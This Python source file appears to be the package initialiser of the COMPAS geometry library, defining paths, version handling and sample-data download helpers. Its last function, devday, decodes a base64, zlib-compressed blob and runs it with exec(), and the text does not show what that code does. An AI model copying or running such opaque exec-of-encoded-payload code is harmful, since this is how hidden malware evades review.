import os
import sys
from pathlib import Path
from typing import Union

from compas.data import json_dump, json_dumps, json_dumpz, json_load, json_loads, json_loadz


__author__ = "Tom Van Mele and many others (see AUTHORS.md)"
__copyright__ = "Copyright 2014-2022 - ETH Zurich, Copyright 2023 - COMPAS Association"
__license__ = "MIT License"
__email__ = "tom.v.mele@gmail.com"
__version__ = "2.16.0"

__all__ = [
    "HERE",
    "HOME",
    "DATA",
    "TEMP",
    "APPDATA",
    "APPTEMP",
    "get",
    "get_bunny",
    "json_dump",
    "json_dumps",
    "json_dumpz",
    "json_load",
    "json_loads",
    "json_loadz",
]


_PACKAGE_DIR = Path(__file__).resolve().parent


def _user_data_directory() -> Path:
    if sys.platform == "win32":
        return Path(os.environ.get("APPDATA", Path.home() / "AppData" / "Roaming")) / "compas-dev" / "COMPAS"
    if sys.platform == "darwin":
        return Path.home() / "Library" / "Application Support" / "COMPAS"
    return Path(os.environ.get("XDG_DATA_HOME", Path.home() / ".local" / "share")) / "COMPAS"


HERE = str(_PACKAGE_DIR)
"""str: Path to the location of the compas package."""

HOME = str(_PACKAGE_DIR.parent.parent)
"""str: Path to the root of the local installation."""

DATA = str(_PACKAGE_DIR / "data" / "samples")
"""str: Path to the data folder of the local installation."""

TEMP = str(_PACKAGE_DIR.parent.parent / "temp")
"""str: Path to the temp folder of the local installation."""

APPDATA = str(_user_data_directory())
"""str: Path to the COMPAS directory in APPDATA."""

APPTEMP = str(Path(APPDATA) / "temp")
"""str: Path to a temp folder in the COMPAS directory in APPDATA."""

# PRECISION = "3f"
# """str:
# The precision used by COMPAS for generation of geometric keys,
# for the comparison of point locations,
# for the parsing of geometry files,
# and for the generation of human-readable representations of geometry objects.

# The string is in the format used by the Python string formating mini language
# for formatting numbers.
# Float formatting (``'<x>f'``) and integer formatting (``'d'``) specifiers are supported.
# """

# Check if COMPAS is installed from git
# If that's the case, try to append the current head's hash to __version__
try:
    git_head_file = str(Path(HOME) / ".git" / "HEAD")

    if os.path.exists(git_head_file):
        # git head file contains one line that looks like this:
        # ref: refs/heads/main
        with open(git_head_file, "r") as git_head:
            _, ref_path = git_head.read().strip().split(" ")
            ref_path = ref_path.split("/")

            git_head_refs_file = str(Path(HOME, ".git", *ref_path))

        if os.path.exists(git_head_refs_file):
            with open(git_head_refs_file, "r") as git_head_ref:
                git_commit = git_head_ref.read().strip()
                __version__ += "-" + git_commit[:8]
except Exception:
    pass


# ==============================================================================
# data
# ==============================================================================


def get(filename: str) -> str:
    """Get the full path to one of the sample data files.

    Parameters
    ----------
    filename
        The path of the data file, relative to the COMPAS sample data folder.

    Returns
    -------
    str
        The local path of the file if it is available in the sample data folder
        of the current installation. Otherwise, the URL of the file in the COMPAS
        GitHub repository.

    Notes
    -----
    Sample data is part of the source repository but not of the distributed
    packages. In an installed package, this function therefore returns the URL
    `https://raw.githubusercontent.com/compas-dev/compas/main/src/compas/data/samples/<filename>`.
    The file readers of COMPAS accept such URLs.

    The file `bunny.ply` is not part of the sample data. It is downloaded with
    [`get_bunny`][compas.get_bunny] instead.

    Examples
    --------
    ```python
    import compas
    from compas.datastructures import Mesh

    mesh = Mesh.from_obj(compas.get("faces.obj"))
    ```

    """
    filename = filename.strip("/")

    if filename.endswith("bunny.ply"):
        return get_bunny()

    localpath = str(Path(DATA) / filename)

    if os.path.exists(localpath):
        return localpath
    else:
        return "https://raw.githubusercontent.com/compas-dev/compas/main/src/compas/data/samples/{}".format(filename)


def get_bunny(localstorage: Union[str, None] = None) -> str:
    """Get the *Stanford Bunny* directly from the Stanford repository.

    Parameters
    ----------
    localstorage
        Path to a local storage folder for saving the downloaded data.
        Defaults to [`APPDATA`][compas.APPDATA].

    Returns
    -------
    str
        Full path to the local file.

    Raises
    ------
    Exception
        If the storage location is not a writable directory.

    Notes
    -----
    The file is downloaded only once. Subsequent calls return the path of the
    previously downloaded file.

    Examples
    --------
    The *Stanford Bunny* is a PLY file.

    ```python
    import compas
    from compas.datastructures import Mesh

    mesh = Mesh.from_ply(compas.get_bunny())
    ```

    """
    import tarfile
    from urllib.request import urlretrieve

    if not localstorage:
        localstorage = APPDATA

    if not os.path.exists(localstorage):
        os.makedirs(localstorage)

    if not os.path.isdir(localstorage):
        raise Exception("Local storage location does not exist: {}".format(localstorage))

    if not os.access(localstorage, os.W_OK):
        raise Exception("Local storage location is not writable: {}".format(localstorage))

    bunny = str(Path(localstorage) / "bunny" / "reconstruction" / "bun_zipper.ply")
    destination = str(Path(localstorage) / "bunny.tar.gz")

    if not os.path.exists(bunny):
        url = "http://graphics.stanford.edu/pub/3Dscanrep/bunny.tar.gz"

        print("Getting the bunny from {} ...".format(url))
        print("This will take a few seconds...")

        urlretrieve(url, destination)

        with tarfile.open(destination) as file:

            def is_within_directory(directory, target):
                abs_directory = os.path.abspath(directory)
                abs_target = os.path.abspath(target)

                prefix = os.path.commonprefix([abs_directory, abs_target])

                return prefix == abs_directory

            def safe_extract(tar, path=".", members=None, numeric_owner=False):
                for member in tar.getmembers():
                    member_path = os.path.join(path, member.name)
                    if not is_within_directory(path, member_path):
                        raise Exception("Attempted Path Traversal in Tar File")

                tar.extractall(path, members, numeric_owner=numeric_owner)

            safe_extract(file, localstorage)

        os.remove(destination)

        print("Got it!\n")

    return bunny


def devday(year, open=True):
    import zlib
    import base64

    if open:
        encoded = b"eJxNksFq20AQhu/7FINPLSSxk1BaBDmYOGkoDjW2ac4jaSQNWu2I3VVStxRy6TG00OTQU6AP0Rfom+QJ8ggduTL0siz/zv/tvz/LBXz+AicncDQ5epVA69nFF6PRyJy+v1xMVzCja7LSkocZbrZD5orSwJESqGJsQzIe5wWmB5ZdPc7pOseNMc+PP76qoR+67G1vYvXP+/z48B3W3OjB4XEymcA+HL5Ojie94w7mkmFkcQmcrS/g4s9vV5bkU/LlHizP5z335zeYZrWTG0t5SQ25GIxZV+hq2EgHUUAD+404gptKoMGcIFYcQHNBKyFwagmebu9VJcjERc9pF8WHPRBfouNP1O/R5YDWghRbbs9KtZsShl70IssFHRizailjtMrTEKE/kM5DaAlrJSXGPN3+gtOK9q+IYc4OYKvMpGHHNSyJA2bVoJ5ZcgxTSx95UN5yLjBjstSgC4P4jqy+4pz6RDhoC3QSdG2Vhh4tNql0O8OiYmu5bdVk9cKsUtguyRILJKvOED26HW6FTaeqlk3+v+EPGNhqnVMrXQxaV87B6H95+Rd/oc5T"  # noqa: E501
        exec(zlib.decompress(base64.b64decode(encoded)).decode().format(year))
